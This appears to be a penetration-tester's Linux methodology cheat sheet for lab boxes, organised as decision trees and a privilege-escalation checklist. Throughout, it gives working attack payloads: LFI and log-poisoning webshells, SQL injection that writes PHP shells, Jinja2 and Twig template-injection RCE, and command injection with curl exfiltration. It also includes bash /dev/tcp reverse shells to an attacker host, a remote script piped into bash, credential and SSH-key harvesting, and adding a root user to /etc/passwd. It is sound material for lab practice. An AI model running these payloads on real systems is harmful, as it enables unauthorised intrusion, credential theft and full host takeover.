
## 🐧 Standalone Linux Box Methodology

> [!ABSTRACT]
> **LINUX FLOW**
> Initial access → stabilize shell → enumerate context → sudo/SUID/capabilities/cron/services/files → exploit → verify root.
>


### [ ] Decision Tree — Linux Initial Access
> [!ABSTRACT]
> **TACTICAL ROUTE**
> Use this as the branch point. Check each applicable path before moving on.
>

> [!EXAMPLE]
> **Decision Tree — Linux Initial Access**
>
```
NMAP OUTPUT ANALYSIS
│
├── Web Port (80/443/8080)?
│   ├── Directory enum → /admin, /backup, /upload, /dev found?
│   ├── CMS? → WPScan/Joomscan → plugin CVE / auth bypass
│   ├── Login page? → default creds, SQLi, brute force
│   ├── File upload? → bypass → webshell
│   ├── LFI/RFI? → log poison → RCE
│   ├── SSTI? → Jinja2/Twig RCE
│   ├── SQLi? → file write → webshell
│   ├── Command injection in params?
│   └── Version-specific CVE? → searchsploit
│
├── FTP (21)?
│   ├── Anonymous login → look for writable dir overlapping with webroot
│   └── Upload PHP shell → trigger via browser
│
├── SSH (22)? → need creds; check other services first
│
├── NFS (111/2049)?
│   └── showmount -e → mount → look for .ssh, creds, writable dirs
│
└── SNMP (161 UDP)?
    └── community string → dump info → find creds/usernames


```


### [ ] Linux Web Attack Techniques

> [!EXAMPLE]
> **Linux Web Attack Techniques**
>
```
# ── LFI ──────────────────────────────────────────────────────
# Basic traversal:
/page.php?file=../../../../etc/passwd
/page.php?file=../../../../etc/shadow    # if lucky
/page.php?file=/proc/self/environ        # environment vars

# PHP wrappers:
/page.php?file=php://filter/convert.base64-encode/resource=config.php
# Decode: echo '<BASE64_OUTPUT>' | base64 -d

# RCE via data wrapper:
/page.php?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+

# Log Poisoning → RCE (LFI + writable log):
# Step 1: Inject PHP into Apache/Nginx access log via User-Agent:
curl -A '<?php system($_GET["cmd"]); ?>' http://<TARGET_IP>/
# Step 2: Include log file:
/page.php?file=/var/log/apache2/access.log&cmd=id
# Other log paths: /var/log/auth.log, /var/log/vsftpd.log, /proc/self/fd/1

# SSH log poisoning:
ssh '<?php system($_GET["cmd"]); ?>'@<TARGET_IP>
/page.php?file=/var/log/auth.log&cmd=whoami

# ── SQL Injection ─────────────────────────────────────────────
# Manual test: ' OR '1'='1'-- -
# UNION-based read:
' UNION SELECT 1,load_file('/etc/passwd'),3-- -
# File write (needs FILE privilege + writable webroot):
' UNION SELECT 1,"<?php system($_GET['cmd']); ?>",3 INTO OUTFILE '/var/www/html/cmd.php'-- -

# sqlmap:
sqlmap -u "http://<TARGET_IP>/login.php" --data="user=admin&pass=x" \
    --level=5 --risk=3 --dbs
sqlmap -u "http://<TARGET_IP>/item?id=1" --os-shell   # Try for direct shell
sqlmap -u "http://<TARGET_IP>/item?id=1" \
    --file-write=/tmp/shell.php \
    --file-dest=/var/www/html/shell.php

# ── File Upload Bypass ────────────────────────────────────────
# 1. MIME type: Change Content-Type to image/jpeg
# 2. Magic bytes prepend: GIF89a
# 3. Double extension: shell.php.jpg, shell.php%00.jpg
# 4. Case variation: shell.pHp, shell.PHP
# 5. Alt extensions: .php3, .php4, .php5, .phtml, .phar, .shtml
# 6. Blacklist bypass: .php7, .inc
# 7. Null byte (older): shell.php%00.gif

# ── SSTI ─────────────────────────────────────────────────────
# Detection (enter in text fields, URL params, headers):
{{7*7}}       → 49 = Jinja2/Twig
${7*7}        → 49 = FreeMarker/Mako
<%= 7*7 %>    → 49 = ERB (Ruby)
#{7*7}        → 49 = Ruby/Pebble

# Jinja2 RCE payloads:
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
# Reverse shell:
{{config.__class__.__init__.__globals__['os'].popen('bash -c "bash -i >& /dev/tcp/<LHOST>/4444 0>&1"').read()}}

# Twig RCE:
{{['id']|filter('system')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}

# ── Command Injection ─────────────────────────────────────────
# Test chars: ; | || && & ` $() \n %0a
ping=127.0.0.1; whoami
ping=127.0.0.1|whoami
ping=127.0.0.1`whoami`
# URL encoded semicolon: %3B
# Blind injection (OOB):
ping=127.0.0.1; curl http://<LHOST>/?x=$(id|base64)

```


### [ ] Linux Privilege Escalation Checklist
> [!ATTENTION]
> **POST-EXPLOIT CHECKPOINT**
> Run automated enumeration, then manually verify the high-value findings. Do not stop at the first non-result.
>

> [!EXAMPLE]
> **Linux Privilege Escalation Checklist**
>
```
# ═══════════════════════════════════════════════════════════
# STEP 1 — AUTOMATED (always run immediately after shell)
# ═══════════════════════════════════════════════════════════
# Host linpeas on attacker:
python3 -m http.server 80

# Run on victim:
curl http://<LHOST>/linpeas.sh | bash 2>/dev/null | tee /tmp/linpeas.out
# Read output: look for RED/YELLOW highlights first

# ═══════════════════════════════════════════════════════════
# STEP 2 — MANUAL CHECKS (don't skip even after linpeas)
# ═══════════════════════════════════════════════════════════

# ── Context ──────────────────────────────────────────────────
whoami && id && hostname
uname -a && cat /etc/os-release
env | grep -i "pass\|key\|secret\|token"
cat ~/.bash_history
cat /home/*/.bash_history 2>/dev/null

# ── Sudo ─────────────────────────────────────────────────────
sudo -l
# NOPASSWD results → check GTFObins immediately
# Common escalations:
#   sudo find . -exec /bin/bash \; -p
#   sudo python3 -c 'import os; os.system("/bin/bash")'
#   sudo vim → :!/bin/bash
#   sudo awk 'BEGIN {system("/bin/bash")}'
#   sudo env /bin/bash
#   sudo nmap --interactive → !sh (old nmap)
#   sudo /bin/bash  (if bash listed)
# env_keep+=LD_PRELOAD:
#   gcc -fPIC -shared -o /tmp/pe.so pe.c -nostartfiles
#   sudo LD_PRELOAD=/tmp/pe.so <allowed_binary>

# ── SUID/GUID ────────────────────────────────────────────────
find / -perm -4000 -type f 2>/dev/null | xargs ls -la
find / -perm -2000 -type f 2>/dev/null | xargs ls -la
# Each result → check GTFObins (https://gtfobins.github.io/)
# Custom SUID? → strings <binary> → PATH hijack? → ltrace/strace

# ── Capabilities ────────────────────────────────────────────
getcap -r / 2>/dev/null
# cap_setuid+ep  → python3 -c "import os; os.setuid(0); os.system('/bin/bash')"
# cap_net_bind   → bind port < 1024
# cap_dac_read_search → read any file (tar exploit)
# /usr/bin/python3 = cap_setuid → instant root

# ── Cron Jobs ────────────────────────────────────────────────
cat /etc/crontab
ls -la /etc/cron.d/ /etc/cron.hourly/ /etc/cron.daily/
crontab -l
cat /var/spool/cron/crontabs/* 2>/dev/null
# Look for:
# - Root-owned cron running writable script → add revshell to script
# - Wildcard in cron (tar/rsync) → wildcard injection
# - Relative path binary in root cron → PATH hijack

# Wildcard injection example (tar):
# Cron: tar czf backup.tar.gz /var/www/html/*
echo "" > '--checkpoint=1'
echo "" > '--checkpoint-action=exec=bash shell.sh'
echo 'bash -i >& /dev/tcp/<LHOST>/4444 0>&1' > shell.sh

# ── Services running as root ─────────────────────────────────
ps aux | grep root | grep -v "\[" | grep -v "kthreadd"
ss -tlnp   # local-only services (only accessible from victim)
# Internal service → port forward to attacker → exploit

# ── Writable files ──────────────────────────────────────────
find / -writable -not -path "/proc/*" -not -path "/sys/*" \
    -not -path "/dev/*" -type f 2>/dev/null

# /etc/passwd writable → add root user:
openssl passwd -1 haxpass      # generates hash
echo 'hax:$1$HASH:0:0:root:/root:/bin/bash' >> /etc/passwd
su hax   # password: haxpass

# /etc/shadow readable → hashcat/john

# ── NFS no_root_squash ──────────────────────────────────────
cat /etc/exports
# If: /share *(rw,no_root_squash) → 
# On attacker (as root):
mkdir /mnt/nfs
mount -t nfs <TARGET_IP>:/share /mnt/nfs
cp /bin/bash /mnt/nfs/
chmod +s /mnt/nfs/bash     # set SUID as root
# On victim:
/tmp/bash -p               # spawns root shell

# ── Docker ──────────────────────────────────────────────────
id | grep -i docker
groups | grep -i docker
# If in docker group:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh

# ── PATH Hijacking ──────────────────────────────────────────
# Find scripts run as root calling relative paths:
strings /usr/local/sbin/rootscript | grep -v "/"
# If finds "service" without full path:
echo -e '#!/bin/bash\nbash -i >& /dev/tcp/<LHOST>/4444 0>&1' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
# Trigger the root script

# ── Interesting Files ────────────────────────────────────────
find / -name "*.conf" -o -name "*.config" -o -name "*.xml" \
    -o -name "*.ini" -o -name "*.bak" -o -name "*.old" \
    -o -name "*.zip" -o -name "*.db" -o -name "*.kdbx" \
    2>/dev/null | grep -v proc | grep -v sys | head -50

grep -r "password\|passwd\|pwd\|secret\|token\|key" \
    /var/www/html/ /opt/ /home/ /etc/ 2>/dev/null | grep -v ".pyc"

find / -name "id_rsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null

# ── Kernel Exploits (LAST RESORT) ────────────────────────────
uname -r
searchsploit linux kernel $(uname -r | cut -d- -f1)
# DirtyCow:   CVE-2016-5195 (kernel < 4.8.3)
# Dirty Pipe: CVE-2022-0847 (kernel 5.8–5.16.11)
# PwnKit:     CVE-2021-4034 (all distros, pkexec)

```


### [ ] Linux PrivEsc Decision Tree
> [!ABSTRACT]
> **TACTICAL ROUTE**
> Use this as the branch point. Check each applicable path before moving on.
>

> [!EXAMPLE]
> **Linux PrivEsc Decision Tree**
>
```
sudo -l → any NOPASSWD?
    └── GTFObins → ROOT ✓

SUID binary found?
    ├── Known binary in GTFObins → ROOT ✓
    ├── Custom binary → strings/ltrace → PATH hijack?
    └── Relative path call → inject malicious binary → ROOT ✓

Capabilities found?
    └── cap_setuid → setuid(0) → ROOT ✓

Cron writable script?
    └── Append reverse shell → ROOT ✓

Cron wildcard (tar/rsync)?
    └── Wildcard injection → ROOT ✓

/etc/passwd writable?
    └── Add root user → ROOT ✓

NFS no_root_squash?
    └── Mount + SUID bash → ROOT ✓

Docker group?
    └── docker run -v /:/mnt → chroot → ROOT ✓

Internal service (ss -tlnp) as root?
    └── Port forward → exploit locally → ROOT ✓

Nothing? → Kernel exploit (check exact version)


```


---

